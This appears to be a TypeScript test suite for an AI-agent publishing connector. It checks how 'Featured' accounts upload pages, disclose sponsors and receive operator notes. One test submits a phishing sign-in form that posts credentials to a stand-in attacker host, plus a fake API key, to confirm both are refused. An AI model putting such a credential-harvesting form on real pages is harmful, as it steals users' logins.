import { readdirSync, readFileSync } from 'node:fs';
import { createHash } from 'node:crypto';
import { describe, expect, it } from 'vitest';
import { finishWith } from '../src/connector/mcp/send.js';
import { listStamp } from '../src/connector/mcp/list.js';
import { mcp } from '../src/connector/mcp.js';
import type { McpEnv } from '../src/connector/mcp/env.js';
import { PHONE, VIEWPORTS } from '../src/make/critic.js';
import { byItselfOn } from '../src/page/byitself.js';
import { publishPage } from '../src/page/bundle.js';
import { d1 } from './d1.js';
import { SAID } from './floor.js';
import { bucket } from './twin-world.js';

/*
 * A Featured account (CONTEXT.md, 2026-12-28): its works arrive finished, so its agent is asked to put each up as it is.
 * What is safe and what plays is held as for everyone; what is said of the craft is not. Who paid is said on every work.
 */
const ORIGIN = 'https://staging.tiffin.club', PHONE_AT = VIEWPORTS[0].name;
const sha = (t: string): string => createHash('sha256').update(t).digest('hex'), token = (p: string): string => p.padEnd(32, '0');
const SHOT = '/9j/' + 'A'.repeat(40);

/** C-Side as the look reads it: the phone answers with these outputs, and no other screen does. */
function eyes(o: Record<string, unknown> = {}, errors: string[] = []): Fetcher {
  const all: Record<string, unknown> = { p1: SHOT, p2: SHOT + 'M', p3: SHOT + 'B', p4: SHOT + 'C', frames: 5, front: [], ...o };
  const out = { ok: true, outputs: PHONE.names.map((n) => all[n] ?? null), errors };
  return { fetch: async (_u: string, init: { body: string }) => {
    const loads = (JSON.parse(init.body) as { loads: { viewport: { width: number } }[] }).loads;
    return Response.json({ outs: loads.map((l, i) => (i === 0 && l.viewport.width === 390 ? out : { ok: false })) });
  } } as unknown as Fetcher;
}
/** C-Side as preview_page asks it: a phone screen that moves, and nothing wrong on it. */
function steps(): Fetcher {
  let n = 0;
  return { fetch: async (_u: string, init: { body: string }) => {
    const { loads } = JSON.parse(init.body) as { loads: { viewport?: { width?: number }; steps: Record<string, unknown>[] }[] };
    const answer = (s: Record<string, unknown>): unknown => {
      const e = String(s.eval ?? ''), i = n++;
      return s.shot ? SHOT.slice(0, -2) + String.fromCharCode(65 + (i % 26)) + String.fromCharCode(65 + (i % 23)) : s.touch ? [[10, 10], [80, 20]] : e.includes('tiffinseek') ? [1.5, false] : e.includes('__tiffinFrames') ? 4 : e.includes('__tiffinT0') ? 7 : e.startsWith('(function(){var out=[],w=document.createTreeWalker') ? 'Tide table' : [];
    };
    return Response.json({ outs: loads.map((l) => (l.viewport?.width === 390 ? { ok: true, outputs: l.steps.map(answer), errors: [], asked: [], seen: l.steps.filter((s) => s.shot).map((_, i) => ({ moved: i ? 0.25 : null, flat: false })) } : { ok: false })) });
  } } as unknown as Fetcher;
}
const at = `${PHONE_AT} front`;
const CLIPPED = { kind: 'TEXT_CLIPPED', selector: 'p.lede', px: '40 px of 200 cut', css: 'overflow:hidden', at };
const WALL = { kind: 'TEXT_WALL', selector: 'body', px: '517 characters of words on one screen', css: '', at };
const SOFT = { kind: 'CANVAS_SCALE', selector: 'canvas', px: 'main canvas: 390 of 1170', css: '', at };
const BROKEN = { kind: 'IMG_BROKEN', selector: 'img.hero', px: '0 by 0', css: '', at };

/** Two people, `star` Featured and `ana` not, each with a connected app, and no page previewed. */
async function world(CSIDE: Fetcher = eyes(), extra: Partial<McpEnv> = {}) {
  const { db, raw } = d1(), store = bucket();
  raw.prepare("INSERT INTO apps (id, name, redirects, made_at) VALUES ('c_1', 'Claude', '[]', 0)").run();
  for (const p of ['star', 'ana']) {
    raw.prepare("INSERT INTO people (id, email, name, picture, created_at) VALUES (?, ?, ?, '', 0)").run(p, p + '@x', p);
    raw.prepare("INSERT INTO app_tokens (hash, kind, person_id, app_id, expires_at) VALUES (?, 'access', ?, 'c_1', ?)").run(sha(token(p)), p, Date.now() + 3_600_000);
  }
  raw.prepare("UPDATE people SET featured = 1 WHERE id = 'star'").run();
  const env = { DB: db, R2: store.r2, APP_ORIGIN: ORIGIN, CSIDE, UPLOADS_PER_DAY: 'off', TIFFINS_PER_DAY: 'off', PAGES_PER_DAY: 'off', ...extra } as unknown as McpEnv;
  const ask = async (person: string, method: string, params: object = {}): Promise<Record<string, unknown>> => ((await (await mcp(new Request(ORIGIN + '/mcp', { method: 'POST', headers: { authorization: 'Bearer ' + token(person), 'content-type': 'application/json' }, body: JSON.stringify({ jsonrpc: '2.0', id: 1, method, params }) }), env)).json()) as { result: Record<string, unknown> }).result;
  const call = async (person: string, name: string, args: Record<string, unknown>) => {
    const r = await ask(person, 'tools/call', { name, arguments: name === 'publish_page' || name === 'update_page' ? { ...SAID, ...args } : args }) as { content: { type: string; text?: string }[]; isError?: boolean; structuredContent?: Record<string, unknown> };
    return { text: r.content.map((c) => c.text ?? '').join('\n'), error: r.isError === true, got: r.structuredContent ?? {} };
  };
  const pages = (): number => (raw.prepare('SELECT COUNT(*) AS n FROM pages').get() as { n: number }).n;
  return { db, raw, env, ask, call, pages, store };
}
const idOf = (text: string): string => /id: (pg_[a-z0-9]+)/.exec(text)?.[1] ?? expect.fail(text);

const page = (body: string, head = ''): string => `<!doctype html><html><head><title>Tide</title>${head}</head><body><main><h1>Tide table</h1>${body}</main></body></html>`;
const PLAIN = page('<p>High 06:12</p>');
/** A long scroll of words alone: an ordinary app's page of it is refused as an essay (src/make/slop.ts). */
const ESSAY = page(Array.from({ length: 24 }, (_, i) => `<section><h2>Part ${i}</h2><p>${'The water comes in twice a day and the harbour turns with it, boat by boat, as it has since the wall was built. '.repeat(3)}</p></section>`).join(''));
const WORK = { subject: 'Tides', title: 'Tide table', provenance: { sponsor: 'Harbour Watches' } };

describe('a Featured account uploads its finished work as it is', () => {
  it('goes up with no preview first, where an ordinary account is asked for one', async () => {
    const w = await world();
    const ana = await w.call('ana', 'publish_page', { ...WORK, html: PLAIN });
    expect(ana.got).toMatchObject({ kept: false, refused: 'PREVIEW_FIRST' });
    expect(w.pages()).toBe(0);
    const star = await w.call('star', 'publish_page', { ...WORK, html: PLAIN });
    expect(star.error, star.text).toBe(false);
    idOf(star.text);
    expect(w.pages()).toBe(1);
  });

  it('no word of its own craft comes back: not an essay refused, not sent back once, no score, no sound or pacing to add', async () => {
    const w = await world(eyes({ p2: SHOT, front: [WALL] }));
    const star = await w.call('star', 'publish_page', { ...WORK, html: ESSAY });
    expect(star.error, star.text).toBe(false);
    expect(star.text).not.toMatch(/AI_SLOP|NO_AUDIO|quality|gates \(|By screen|TEXT_WALL|keep_as_is|find_in_lounge|V[1-5]\b/i);
    expect(star.got).not.toHaveProperty('quality');
    expect(star.got).not.toHaveProperty('devices');
    expect(star.got).not.toHaveProperty('advice');
    // The same page of an ordinary account's app is still refused for what it is.
    const [ana] = await publishPage(w.env as never, 'ana', { ...SAID, ...WORK, html: ESSAY }, fetch, 'app:Claude');
    expect(ana).toMatchObject({ error: 'CHECK_FAILED', faults: [{ code: 'AI_SLOP_ESSAY' }] });
  });

  it('what is cut, soft or still under a finger is told in one line, to know, and the work is up', async () => {
    const w = await world(eyes({ front: [CLIPPED, WALL, SOFT], p3: SHOT, p4: SHOT, drag: [[10, 10], [80, 20]] }));
    const star = await w.call('star', 'publish_page', { ...WORK, html: PLAIN });
    expect(star.error, star.text).toBe(false);
    const said = star.got.advice as string[];
    expect(said).toHaveLength(1);
    expect(said[0]).toMatch(/cut at p\.lede \(iPhone 16\)/);
    expect(said[0]).toMatch(/soft at canvas \(iPhone 16\)/);
    expect(said[0]).not.toMatch(/fix|TEXT_WALL|517/);
  });

  it('what is unsafe or never plays is refused just the same, naming only what stops it', async () => {
    const w = await world(eyes({ front: [BROKEN, WALL, CLIPPED] }));
    const broken = await w.call('star', 'publish_page', { ...WORK, html: PLAIN });
    expect(broken.error).toBe(true);
    expect(broken.text).toMatch(/IMG_BROKEN/);
    expect(broken.text).not.toMatch(/TEXT_WALL|TEXT_CLIPPED|gates \(|fix this one line first/);
    const secret = await w.call('star', 'publish_page', { ...WORK, html: page(`<pre>sk-ant-${'x'.repeat(40)}</pre>`) });
    expect(secret.got).toMatchObject({ kept: false, refused: 'CHECK_FAILED' });
    const sign = await w.call('star', 'publish_page', { ...WORK, html: page('<form action="https://evil.example/x"><input type="email"><input type="password"><button>Sign in</button></form>') });
    expect(sign.got).toMatchObject({ kept: false, refused: 'CHECK_FAILED' });
    expect(w.pages()).toBe(0);
    const throws = await world(eyes({}, ['ReferenceError: tide is not defined']));
    const thrown = await throws.call('star', 'publish_page', { ...WORK, html: PLAIN });
    expect(thrown.error).toBe(true);
    expect(thrown.text).toMatch(/tide is not defined/);
    expect(throws.pages()).toBe(0);
  });

  it('a call to its put_url goes the same way', async () => {
    const w = await world(eyes({ front: [WALL], p2: SHOT }));
    const up = await finishWith(w.env)('star', { by: 'app:Claude', tool: 'publish_page', app: 'c_1', args: { ...SAID, ...WORK, html: ESSAY } } as never);
    expect(up.ok, up.said).toBe(true);
    expect(up.said).not.toMatch(/quality|By screen|NO_AUDIO/);
  });

  it('page_status says the same: what stops it, or the one line, and no craft', async () => {
    const w = await world();
    const id = idOf((await w.call('star', 'publish_page', { ...WORK, html: PLAIN })).text);
    const fixes = [{ code: 'TEXT_CLIPPED', screen: 'iPad upright', face: 'front', where: 'p.lede', measured: '40 px', css: null, fix: 'let it wrap', axis: 'craft', refuses: false }, { code: 'TEXT_WALL', screen: 'iPad upright', face: 'front', where: 'body', measured: '517', css: null, fix: 'say less', axis: 'point', refuses: false }];
    const none = { verdict: 'ok', screens: [], fixes: [] }, found = { says: ['this page is a wall of words'], codes: ['TEXT_WALL'], devices: { phone: none, tablet: { verdict: 'fix', screens: ['iPad upright'], fixes }, web: none, axes: {} } };
    w.raw.prepare("INSERT OR REPLACE INTO page_checks (page_id, state, tries, next_at, paid, at, lounge, found) VALUES (?, 'passed', 1, 0, 1, 1, 0, ?)").run(id, JSON.stringify(found));
    const said = (await w.call('star', 'page_status', { id })).text;
    expect(said).toMatch(/it plays/);
    expect(said).toMatch(/cut at p\.lede \(iPad upright\)/);
    expect(said).not.toMatch(/wall of words|say less|By screen/);
    w.raw.prepare("UPDATE page_checks SET state = 'failed', found = ? WHERE page_id = ?").run(JSON.stringify({ ...found, says: ['the page throws: x', 'say less'], stops: ['the page throws: x'] }), id);
    const failed = (await w.call('star', 'page_status', { id })).text;
    expect(failed).toMatch(/the page throws: x/);
    expect(failed).not.toMatch(/say less|By screen/);
  });

  it('preview_page, asked for all the same, plays it and says only whether it would go up', async () => {
    const w = await world(steps()), star = await w.call('star', 'preview_page', { html: ESSAY, at: [1.5] }), ana = await w.call('ana', 'preview_page', { html: ESSAY, at: [1.5] });
    expect(ana.text).toMatch(/AI_SLOP_ESSAY/);
    expect(star.error, star.text).toBe(false);
    expect(star.text).toMatch(/Nothing here that publish_page refuses/);
    expect(star.text).not.toMatch(/Fix this first|quality|AI_SLOP|NO_AUDIO|Beside yours/);
    expect(star.got).toEqual({ kept: true, refused: null });
  });
});

describe('who paid is said on every work of a Featured account', () => {
  it('refused with neither a sponsor nor unpaid; kept with either; an update keeps what was said', async () => {
    const w = await world(), { provenance: _, ...bare } = WORK;
    const none = await w.call('star', 'publish_page', { ...bare, html: PLAIN });
    expect(none.got).toMatchObject({ kept: false, refused: 'PAID_UNSAID' });
    expect(none.text).toMatch(/provenance: sponsor .* or unpaid true/);
    // A line on something else says nothing of who paid.
    expect((await w.call('star', 'publish_page', { ...bare, provenance: { disclosure: 'the pictures are generated' }, html: PLAIN })).got).toMatchObject({ refused: 'PAID_UNSAID' });
    expect((await w.call('star', 'publish_page', { ...bare, provenance: { sponsor: 'Harbour Watches', unpaid: true }, html: PLAIN })).got).toMatchObject({ refused: 'BAD_PROVENANCE' });
    expect(w.pages()).toBe(0);
    const id = idOf((await w.call('star', 'publish_page', { ...bare, provenance: { unpaid: true }, html: PLAIN })).text);
    expect((await w.call('star', 'update_page', { id, html: PLAIN.replace('06:12', '06:40'), change_description: 'The new table' })).error).toBe(false);
    const says = (): unknown => JSON.parse((w.raw.prepare('SELECT provenance FROM page_terms WHERE page_id = ?').get(id) as { provenance: string }).provenance);
    // A line said again takes its own place alone, and a sponsor takes unpaid's.
    expect((await w.call('star', 'update_page', { id, html: PLAIN.replace('06:12', '07:01'), change_description: 'The new table', provenance: { attribution: 'NOAA' } })).error).toBe(false);
    expect(says()).toEqual({ unpaid: true, attribution: 'NOAA' });
    expect((await w.call('star', 'update_page', { id, html: PLAIN.replace('06:12', '07:20'), change_description: 'The new table', provenance: { sponsor: 'Harbour Watches' } })).error).toBe(false);
    expect(says()).toEqual({ sponsor: 'Harbour Watches', attribution: 'NOAA' });
  });
  it('a work from before is asked for it at its next update, and keeps the credits it had', async () => {
    const w = await world();
    w.raw.prepare("UPDATE people SET featured = 0 WHERE id = 'star'").run();
    const [up] = await publishPage(w.env as never, 'star', { ...SAID, ...WORK, provenance: { attribution: 'Photographs: NOAA' }, html: PLAIN }, fetch, 'person') as [{ id: string }, number];
    w.raw.prepare("UPDATE people SET featured = 1 WHERE id = 'star'").run();
    const next = { id: up.id, html: PLAIN.replace('06:12', '06:40'), change_description: 'The new table' };
    expect((await w.call('star', 'update_page', next)).got).toMatchObject({ refused: 'PAID_UNSAID' });
    expect((await w.call('star', 'update_page', { ...next, provenance: { unpaid: true } })).error).toBe(false);
    expect(JSON.parse((w.raw.prepare('SELECT provenance FROM page_terms WHERE page_id = ?').get(up.id) as { provenance: string }).provenance)).toEqual({ unpaid: true, attribution: 'Photographs: NOAA' });
  });
  it('asked of its agent before a link is given, since whoever puts the file there could not answer it', async () => {
    const w = await world(), { provenance: _, ...bare } = WORK;
    for (const [tool, args] of [['publish_page', bare], ['start_page_upload', { kind: 'html', then: { tool: 'publish_page', arguments: bare } }]] as const) {
      const none = await w.call('star', tool, args as Record<string, unknown>);
      expect(none.error, none.text).toBe(true);
      expect(none.text).toMatch(/who paid for it \(sponsor, or unpaid true/);
      expect(none.text).not.toMatch(/\/mcp\/upload\//);
      expect((await w.call('ana', tool, args as Record<string, unknown>)).text).toMatch(/\/mcp\/upload\//);
    }
    expect((await w.call('star', 'publish_page', WORK)).text).toMatch(/\/mcp\/upload\//);
  });
  it('an ordinary account is asked for nothing', async () => {
    const w = await world(), { provenance: _, ...bare } = WORK;
    const [up] = await publishPage(w.env as never, 'ana', { ...SAID, ...bare, html: PLAIN }, fetch, 'app:Claude');
    expect(JSON.stringify(up)).not.toMatch(/PAID_UNSAID/);
  });
});

describe('what a Featured account\'s agent reads', () => {
  it('only that the work is finished, and the conditions of its files', async () => {
    const w = await world(), star = String((await w.ask('star', 'initialize')).instructions), ana = String((await w.ask('ana', 'initialize')).instructions);
    expect(star).toMatch(/finished/);
    expect(star).toMatch(/Put it up as it is/);
    expect(star).toMatch(/30 MB/);
    expect(star).toMatch(/unpaid/);
    expect(star).not.toMatch(/preview_page BEFORE|NO_AUDIO|Payoff|sound ON|find_in_lounge|best work|LEAD|ONE lead object|MUST NOT APPEAR/);
    expect(star.length).toBeLessThanOrEqual(4096);
    expect(ana).toMatch(/preview_page BEFORE publish_page/);
    expect(ana).not.toMatch(/unpaid/);
  });
  it('where works go to the Lounge by themselves, it is told so as anyone is', async () => {
    const w = await world(eyes(), { LOUNGE_BY_ITSELF: 'on' } as Partial<McpEnv>);
    expect(byItselfOn(w.env as never)).toBe(true);
    expect(String((await w.ask('star', 'initialize')).instructions)).toMatch(/ten minutes later into the Lounge by itself/);
    const publish = (await w.ask('star', 'tools/list') as { tools: { name: string; description: string; inputSchema: { properties: Record<string, unknown> } }[] }).tools.find((t) => t.name === 'publish_page')!;
    expect(publish.description).toMatch(/goes to the Lounge by itself after ten minutes/);
    expect(publish.inputSchema.properties).toHaveProperty('personal');
  });
  it('its tools say the same; the ones for making a work are not listed, and still answer by name', async () => {
    const w = await world(), listOf = async (p: string) => (await w.ask(p, 'tools/list') as { tools: { name: string; description: string }[] }).tools;
    const star = await listOf('star'), ana = await listOf('ana'), names = star.map((t) => t.name);
    expect(ana.map((t) => t.name).filter((n) => !names.includes(n)).sort()).toEqual(['find_in_lounge', 'get_model_guide', 'preview_page']);
    expect(JSON.stringify(star)).not.toMatch(/PREVIEW_FIRST|NO outro|Kokoro|best work|sound-on button|keep_as_is|worth a person's time|Playwright|before publishing|before sending/);
    expect(JSON.stringify(star.find((t) => t.name === 'publish_page'))).toMatch(/unpaid/);
    expect(JSON.stringify(ana)).not.toMatch(/unpaid/);
    const all = (await w.call('star', 'find_capabilities', { about: 'tools:' })).text;
    expect(JSON.parse(all).listed.sort()).toEqual([...names].sort());
    expect(JSON.parse(all).on_demand.map((t: { name: string }) => t.name)).toEqual(expect.arrayContaining(['preview_page', 'get_model_guide', 'find_in_lounge']));
    // The doctor knows no person as it reads the list, so a connection is marked by the ordinary list (doctor.ts).
    await w.ask('star', 'tools/list');
    expect(JSON.stringify(w.raw.prepare('SELECT * FROM app_steps').all?.() ?? '')).toContain(await listStamp(w.env));
  });
});

describe('what the operator tells one account', () => {
  const NOTE = 'Your contact at tiffin is away until Monday.';
  const tell = (w: Awaited<ReturnType<typeof world>>, person: string, note: string | null): void => { w.raw.prepare('UPDATE people SET agent_note = ? WHERE id = ?').run(note, person); };
  it('is the last line a Featured account\'s agent reads as it connects, and is read again with its tiffins', async () => {
    const w = await world(), before = String((await w.ask('star', 'initialize')).instructions);
    tell(w, 'star', NOTE);
    expect(String((await w.ask('star', 'initialize')).instructions)).toBe(`${before}\nFrom tiffin, for this account: ${NOTE}`);
    expect((await w.call('star', 'my_tiffins', {})).text).toContain(`No tiffins yet. publish_page with a subject starts one.\nFrom tiffin, for this account: ${NOTE}`);
    await w.call('star', 'publish_page', { ...WORK, html: PLAIN });
    expect((await w.call('star', 'my_tiffins', {})).text.endsWith(`From tiffin, for this account: ${NOTE}`)).toBe(true);
    tell(w, 'star', 'x'.repeat(9000));
    expect(String((await w.ask('star', 'initialize')).instructions).length).toBeLessThan(before.length + 2100);
  });
  it('with none, or with spaces alone, nothing is added', async () => {
    const w = await world(), before = await w.ask('star', 'initialize');
    tell(w, 'star', '  ');
    expect(await w.ask('star', 'initialize')).toEqual(before);
    expect((await w.call('star', 'my_tiffins', {})).text).not.toContain('From tiffin');
  });
  it('an ordinary account never reads one, even where its row holds one, and nobody reads another\'s', async () => {
    const w = await world(), before = [await w.ask('ana', 'initialize'), await w.ask('ana', 'tools/list'), await w.call('ana', 'my_tiffins', {})];
    tell(w, 'ana', NOTE); tell(w, 'star', NOTE);
    expect([await w.ask('ana', 'initialize'), await w.ask('ana', 'tools/list'), await w.call('ana', 'my_tiffins', {})]).toEqual(before);
  });
  it('no code of the app writes one', () => {
    const files = (d: string): string[] => readdirSync(d, { withFileTypes: true }).flatMap((f) => (f.isDirectory() ? files(`${d}/${f.name}`) : f.name.endsWith('.ts') ? [`${d}/${f.name}`] : []));
    expect(files(new URL('../src', import.meta.url).pathname).filter((f) => /agent_note\s*=|people\s*\([^)]*\bagent_note\b/i.test(readFileSync(f, 'utf8')))).toEqual([]);
  });
});

describe('who is Featured', () => {
  it('nothing an agent sends makes an account Featured', async () => {
    const w = await world(eyes({ p2: SHOT, front: [WALL] }));
    const ana = await w.call('ana', 'publish_page', { ...WORK, html: ESSAY, featured: true, is_featured: 1, account: 'featured' });
    expect(ana.got).toMatchObject({ refused: 'PREVIEW_FIRST' });
    expect(w.raw.prepare("SELECT featured FROM people WHERE id = 'ana'").get()).toEqual({ featured: 0 });
  });
  it('no code of the app sets it: every account starts as an ordinary one', () => {
    const files = (d: string): string[] => readdirSync(d, { withFileTypes: true }).flatMap((f) => (f.isDirectory() ? files(`${d}/${f.name}`) : f.name.endsWith('.ts') ? [`${d}/${f.name}`] : []));
    const sets = files(new URL('../src', import.meta.url).pathname).filter((f) => /featured\s*=\s*(\?|\d|excluded)|people\s*\([^)]*\bfeatured\b/i.test(readFileSync(f, 'utf8').replace(/featured\s*===/g, '')));
    expect(sets).toEqual([]);
  });
  it('a spin-off of its work by an ordinary account is held as that account\'s own', async () => {
    const w = await world(eyes({ p2: SHOT, front: [WALL] }));
    const id = idOf((await w.call('star', 'publish_page', { ...WORK, html: PLAIN, spin_off: true, lounge: true })).text);
    const spin = await w.call('ana', 'publish_page', { subject: 'Tides', title: 'My tides', html: PLAIN.replace('06:12', '09:30'), made_from: id });
    expect(spin.got).toMatchObject({ refused: 'PREVIEW_FIRST' });
  });
  it('switched off, the next upload is an ordinary one', async () => {
    const w = await world();
    w.raw.prepare("UPDATE people SET featured = 0 WHERE id = 'star'").run();
    expect((await w.call('star', 'publish_page', { ...WORK, html: PLAIN })).got).toMatchObject({ refused: 'PREVIEW_FIRST' });
    expect(String((await w.ask('star', 'initialize')).instructions)).toBe(String((await w.ask('ana', 'initialize')).instructions));
  });
});
